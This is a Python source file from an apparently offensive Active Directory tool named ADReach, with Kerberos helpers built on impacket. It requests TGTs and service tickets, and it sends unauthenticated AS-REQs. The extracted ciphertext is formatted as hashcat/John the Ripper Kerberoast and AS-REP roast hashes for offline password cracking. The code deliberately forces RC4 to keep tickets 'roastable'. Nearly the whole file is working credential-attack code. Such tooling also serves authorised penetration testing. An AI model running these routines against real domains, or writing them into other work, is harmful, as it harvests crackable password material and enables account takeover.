"""Kerberos wire helpers used by the ADReach roast and delegation modules.

Built on impacket's ASN.1 codecs and crypto primitives. ADReach builds its
own TGS-REQ so it can include the RFC 4120 authenticator checksum over the
request body (key usage 6), which stricter KDCs (Heimdal / Samba) require.
"""
from __future__ import annotations

import datetime
import random
from binascii import hexlify
from dataclasses import dataclass
from typing import Any


class KerberosClientError(RuntimeError):
    """Base error for Kerberos client operations."""


class NotRoastableError(KerberosClientError):
    """The principal requires pre-authentication or otherwise refused roasting."""


@dataclass
class TGT:
    username: str
    realm: str
    kdc: str
    as_rep: bytes
    cipher: Any
    session_key: Any
    etype: int


@dataclass
class ServiceTicket:
    raw: bytes
    etype: int
    ticket_cipher: bytes
    realm: str
    spn: list[str]
    session_key: Any


def _import_impacket() -> dict[str, Any]:
    try:
        from impacket.krb5 import constants
        from impacket.krb5.asn1 import (
            AP_REQ,
            AS_REP,
            AS_REQ,
            KERB_PA_PAC_REQUEST,
            KRB_ERROR,
            TGS_REP,
            TGS_REQ,
            Authenticator,
            EncTGSRepPart,
            seq_set,
            seq_set_iter,
        )
        from impacket.krb5.ccache import CCache
        from impacket.krb5.crypto import Key, _enctype_table
        from impacket.krb5.kerberosv5 import KerberosError, getKerberosTGT, sendReceive
        from impacket.krb5.types import KerberosTime, Principal, Ticket
        from impacket.ntlm import compute_lmhash, compute_nthash
        from pyasn1.codec.der import decoder, encoder
        from pyasn1.type.univ import noValue
    except ImportError as exc:  # pragma: no cover - dependency guard
        raise KerberosClientError("impacket is required: pip install impacket") from exc
    return locals()


def normalize_kdc(raw: str) -> str:
    """Turn a server URL or host into a bare KDC hostname."""
    host = (raw or "").strip()
    for prefix in ("ldap://", "ldaps://", "kerberos://"):
        if host.lower().startswith(prefix):
            host = host[len(prefix):]
    host = host.split("/", 1)[0]
    if host.startswith("["):
        host = host[1:].split("]", 1)[0]
    elif host.count(":") == 1:
        host = host.split(":", 1)[0]
    return host


def _strip_outer_tag(der: bytes) -> bytes:
    """Strip a DER TLV header, returning the value bytes."""
    if len(der) < 2:
        return der
    idx = 1
    length = der[idx]
    idx += 1
    if length & 0x80:
        count = length & 0x7F
        idx += count
    return der[idx:]


def _checksum_for_key(cipher: Any, key: Any, usage: int, data: bytes) -> tuple[int, bytes]:
    """Compute a keyed checksum using the enctype's default checksum type."""
    from impacket.krb5 import crypto

    enctype = int(cipher.enctype)
    if enctype == 23:  # rc4-hmac -> hmac-md5 (-138)
        cksumtype = -138
    elif enctype == 17:  # aes128-cts -> hmac-sha1-96-aes128
        cksumtype = 15
    elif enctype == 18:  # aes256-cts -> hmac-sha1-96-aes256
        cksumtype = 16
    else:
        raise KerberosClientError(f"unsupported session key enctype for TGS-REQ checksum: {enctype}")
    return cksumtype, crypto.make_checksum(cksumtype, key, usage, data)


def request_tgt(
    username: str,
    realm: str,
    kdc: str,
    password: str | None = None,
    nthash: str | None = None,
    lmhash: str | None = None,
    aes_key: str | None = None,
) -> TGT:
    """Request an initial TGT with explicit credentials."""
    mod = _import_impacket()
    constants = mod["constants"]
    getKerberosTGT = mod["getKerberosTGT"]
    Principal = mod["Principal"]
    compute_lmhash = mod["compute_lmhash"]
    compute_nthash = mod["compute_nthash"]
    KerberosError = mod["KerberosError"]

    principal = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    lm, nt = lmhash or "", nthash or ""
    secret = password or ""
    if secret and not nt and not aes_key:
        # Requesting the TGT with NT hashes forces RC4, which keeps the
        # resulting tickets roastable in the common case.
        lm = hexlify(compute_lmhash(secret)).decode()
        nt = hexlify(compute_nthash(secret)).decode()
        secret = ""
    try:
        as_rep, cipher, _old_key, session_key = getKerberosTGT(
            principal, secret, realm.upper(), lm, nt, aes_key or "", kdcHost=kdc
        )
    except KerberosError as exc:
        raise KerberosClientError(f"TGT request failed for {username}: {exc}") from exc

    mod_decoder = mod["decoder"]
    mod_AS_REP = mod["AS_REP"]
    decoded = mod_decoder.decode(as_rep, asn1Spec=mod_AS_REP())[0]
    return TGT(
        username=username,
        realm=realm.upper(),
        kdc=kdc,
        as_rep=as_rep,
        cipher=cipher,
        session_key=session_key,
        etype=int(decoded["enc-part"]["etype"]),
    )


def tgt_from_ccache(path: str, realm: str | None = None, kdc: str | None = None) -> TGT:
    """Load the first TGT from an MIT/impacket ccache file."""
    mod = _import_impacket()
    CCache = mod["CCache"]
    cache = CCache.loadFile(path)
    cred = None
    for candidate in cache.credentials:
        server = candidate["server"].prettyPrint().decode(errors="ignore")
        if server.lower().startswith("krbtgt"):
            cred = candidate
            break
    if cred is None:
        raise KerberosClientError(f"no TGT credential in ccache {path}")
    built = cred.toTGT()
    server = cred["server"].prettyPrint().decode(errors="ignore")
    cred_realm = server.split("@", 1)[1] if "@" in server else (realm or "").upper()
    client = cred["client"].prettyPrint().decode(errors="ignore")
    username = client.split("@", 1)[0]
    tgt_rep = built["KDC_REP"]
    decoded = mod["decoder"].decode(tgt_rep, asn1Spec=mod["AS_REP"]())[0]
    return TGT(
        username=username,
        realm=(realm or cred_realm or "").upper(),
        kdc=kdc or "",
        as_rep=tgt_rep,
        cipher=built["cipher"],
        session_key=built["sessionKey"],
        etype=int(decoded["enc-part"]["etype"]),
    )


def request_tgs(
    tgt: TGT,
    spn: str | None = None,
    *,
    sname_components: list[str] | None = None,
    sname_type: int | None = None,
    kdc: str | None = None,
) -> ServiceTicket:
    """Request a service ticket with an authenticator checksum over req-body."""
    mod = _import_impacket()
    constants = mod["constants"]
    AP_REQ = mod["AP_REQ"]
    AS_REP = mod["AS_REP"]
    TGS_REP = mod["TGS_REP"]
    TGS_REQ = mod["TGS_REQ"]
    Authenticator = mod["Authenticator"]
    EncTGSRepPart = mod["EncTGSRepPart"]
    KerberosTime = mod["KerberosTime"]
    Principal = mod["Principal"]
    Ticket = mod["Ticket"]
    Key = mod["Key"]
    _enctype_table = mod["_enctype_table"]
    decoder = mod["decoder"]
    encoder = mod["encoder"]
    noValue = mod["noValue"]
    seq_set = mod["seq_set"]
    seq_set_iter = mod["seq_set_iter"]
    sendReceive = mod["sendReceive"]
    KerberosError = mod["KerberosError"]

    kdc_host = kdc or tgt.kdc
    if not kdc_host:
        raise KerberosClientError("KDC host is required")

    realm = tgt.realm.upper()
    if sname_components is None:
        if not spn:
            raise KerberosClientError("SPN or sname components required")
        cleaned = spn.split("@", 1)[0]
        if "/" in cleaned:
            service, host = cleaned.split("/", 1)
            sname_components = [service, host]
            default_type = int(constants.PrincipalNameType.NT_SRV_INST.value)
        else:
            sname_components = [cleaned]
            default_type = int(constants.PrincipalNameType.NT_PRINCIPAL.value)
    else:
        default_type = int(constants.PrincipalNameType.NT_SRV_INST.value)
    ptype = int(sname_type) if sname_type is not None else default_type

    decoded_tgt = decoder.decode(tgt.as_rep, asn1Spec=AS_REP())[0]
    ticket = Ticket()
    ticket.from_asn1(decoded_tgt["ticket"])

    now = datetime.datetime.now(datetime.timezone.utc)

    tgs_req = TGS_REQ()
    tgs_req["pvno"] = 5
    tgs_req["msg-type"] = int(constants.ApplicationTagNumbers.TGS_REQ.value)
    req_body = seq_set(tgs_req, "req-body")
    opts = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.renewable_ok.value,
        constants.KDCOptions.canonicalize.value,
    ]
    req_body["kdc-options"] = constants.encodeFlags(opts)
    server_name = Principal()
    server_name.type = ptype
    server_name.components = sname_components
    seq_set(req_body, "sname", server_name.components_to_asn1)
    req_body["realm"] = realm
    req_body["till"] = KerberosTime.to_asn1(now + datetime.timedelta(days=1))
    req_body["nonce"] = random.getrandbits(31)
    etypes = [
        int(constants.EncryptionTypes.rc4_hmac.value),
        int(constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value),
        int(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value),
    ]
    if int(tgt.cipher.enctype) not in etypes:
        etypes.append(int(tgt.cipher.enctype))
    seq_set_iter(req_body, "etype", etypes)

    # RFC 4120 5.5.1: the authenticator carries a checksum of the KDC-REQ-BODY
    # under key usage 6. ``seq_set`` returns the field with its explicit [4]
    # tag, which must be stripped so the checksum covers the inner SEQUENCE
    # exactly as the KDC re-encodes it.
    encoded_req_body = _strip_outer_tag(encoder.encode(req_body))

    # Older impacket releases omit this checksum, which Heimdal KDCs reject
    # with KRB_AP_ERR_INAPP_CKSUM.
    cksum_type, cksum = _checksum_for_key(tgt.cipher, tgt.session_key, 6, encoded_req_body)

    authenticator = Authenticator()
    authenticator["authenticator-vno"] = 5
    authenticator["crealm"] = decoded_tgt["crealm"].asOctets()
    client_name = Principal()
    client_name.from_asn1(decoded_tgt, "crealm", "cname")
    seq_set(authenticator, "cname", client_name.components_to_asn1)
    authenticator["cusec"] = now.microsecond
    authenticator["ctime"] = KerberosTime.to_asn1(now)
    authenticator["cksum"] = noValue
    authenticator["cksum"]["cksumtype"] = cksum_type
    authenticator["cksum"]["checksum"] = cksum

    encrypted_auth = tgt.cipher.encrypt(
        tgt.session_key, 7, encoder.encode(authenticator), None
    )

    ap_req = AP_REQ()
    ap_req["pvno"] = 5
    ap_req["msg-type"] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap_req["ap-options"] = constants.encodeFlags([])
    seq_set(ap_req, "ticket", ticket.to_asn1)
    ap_req["authenticator"] = noValue
    ap_req["authenticator"]["etype"] = tgt.cipher.enctype
    ap_req["authenticator"]["cipher"] = encrypted_auth

    tgs_req["padata"] = noValue
    tgs_req["padata"][0] = noValue
    tgs_req["padata"][0]["padata-type"] = int(
        constants.PreAuthenticationDataTypes.PA_TGS_REQ.value
    )
    tgs_req["padata"][0]["padata-value"] = encoder.encode(ap_req)

    try:
        raw = sendReceive(encoder.encode(tgs_req), realm, kdc_host)
    except KerberosError as exc:
        raise KerberosClientError(f"TGS-REQ failed for {'/'.join(sname_components)}: {exc}") from exc

    tgs_rep = decoder.decode(raw, asn1Spec=TGS_REP())[0]
    cipher_bytes = tgs_rep["ticket"]["enc-part"]["cipher"].asOctets()
    plain = tgt.cipher.decrypt(tgt.session_key, 8, tgs_rep["enc-part"]["cipher"])
    enc_part = decoder.decode(plain, asn1Spec=EncTGSRepPart())[0]
    new_key = Key(enc_part["key"]["keytype"], enc_part["key"]["keyvalue"].asOctets())
    sname = [str(x) for x in tgs_rep["ticket"]["sname"]["name-string"]]
    return ServiceTicket(
        raw=raw,
        etype=int(tgs_rep["ticket"]["enc-part"]["etype"]),
        ticket_cipher=cipher_bytes,
        realm=str(tgs_rep["ticket"]["realm"]),
        spn=sname,
        session_key=new_key,
    )


def format_tgs_hash(ticket: ServiceTicket, account: str, spn: str) -> str:
    """Format a service ticket as a hashcat/JtR kerberoast entry."""
    realm = ticket.realm or ""
    spn_label = spn.replace(":", "~")
    cipher = ticket.ticket_cipher
    if ticket.etype == 23:
        return "$krb5tgs$23$*%s$%s$%s*$%s$%s" % (
            account,
            realm,
            spn_label,
            hexlify(cipher[:16]).decode(),
            hexlify(cipher[16:]).decode(),
        )
    if ticket.etype in (17, 18):
        return "$krb5tgs$%d$%s$%s$*%s*$%s$%s" % (
            ticket.etype,
            account,
            realm,
            spn_label,
            hexlify(cipher[-12:]).decode(),
            hexlify(cipher[:-12]).decode(),
        )
    raise KerberosClientError(f"unsupported ticket enctype for kerberoast: {ticket.etype}")


def request_asrep_hash(username: str, realm: str, kdc: str) -> str:
    """Send an unauthenticated AS-REQ and return the roastable AS-REP hash."""
    mod = _import_impacket()
    constants = mod["constants"]
    AS_REP = mod["AS_REP"]
    AS_REQ = mod["AS_REQ"]
    KERB_PA_PAC_REQUEST = mod["KERB_PA_PAC_REQUEST"]
    KRB_ERROR = mod["KRB_ERROR"]
    KerberosTime = mod["KerberosTime"]
    Principal = mod["Principal"]
    KerberosError = mod["KerberosError"]
    decoder = mod["decoder"]
    encoder = mod["encoder"]
    noValue = mod["noValue"]
    seq_set = mod["seq_set"]
    seq_set_iter = mod["seq_set_iter"]
    sendReceive = mod["sendReceive"]

    realm_upper = realm.upper()
    client_name = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    server_name = Principal(
        f"krbtgt/{realm_upper}", type=constants.PrincipalNameType.NT_PRINCIPAL.value
    )

    as_req = AS_REQ()
    as_req["pvno"] = 5
    as_req["msg-type"] = int(constants.ApplicationTagNumbers.AS_REQ.value)
    pac = KERB_PA_PAC_REQUEST()
    pac["include-pac"] = True
    as_req["padata"] = noValue
    as_req["padata"][0] = noValue
    as_req["padata"][0]["padata-type"] = int(
        constants.PreAuthenticationDataTypes.PA_PAC_REQUEST.value
    )
    as_req["padata"][0]["padata-value"] = encoder.encode(pac)

    req_body = seq_set(as_req, "req-body")
    opts = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.proxiable.value,
    ]
    req_body["kdc-options"] = constants.encodeFlags(opts)
    seq_set(req_body, "sname", server_name.components_to_asn1)
    seq_set(req_body, "cname", client_name.components_to_asn1)
    req_body["realm"] = realm_upper
    till = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=1)
    req_body["till"] = KerberosTime.to_asn1(till)
    req_body["rtime"] = KerberosTime.to_asn1(till)
    req_body["nonce"] = random.getrandbits(31)
    seq_set_iter(req_body, "etype", (int(constants.EncryptionTypes.rc4_hmac.value),))

    try:
        raw = sendReceive(encoder.encode(as_req), realm_upper, kdc)
    except KerberosError as exc:
        raise NotRoastableError(str(exc)) from exc

    try:
        error = decoder.decode(raw, asn1Spec=KRB_ERROR())[0]
    except Exception:
        error = None
    if error is not None:
        raise NotRoastableError(
            f"{username} requires pre-authentication (KDC error {error['error-code']})"
        )

    as_rep = decoder.decode(raw, asn1Spec=AS_REP())[0]
    etype = int(as_rep["enc-part"]["etype"])
    cipher = as_rep["enc-part"]["cipher"].asOctets()
    if etype in (17, 18):
        return "$krb5asrep$%d$%s$%s$%s$%s" % (
            etype,
            username,
            realm_upper,
            hexlify(cipher[-12:]).decode(),
            hexlify(cipher[:-12]).decode(),
        )
    if etype == 23:
        return "$krb5asrep$23$%s@%s:%s$%s" % (
            username,
            realm_upper,
            hexlify(cipher[:16]).decode(),
            hexlify(cipher[16:]).decode(),
        )
    raise NotRoastableError(f"unsupported AS-REP enctype {etype} for {username}")
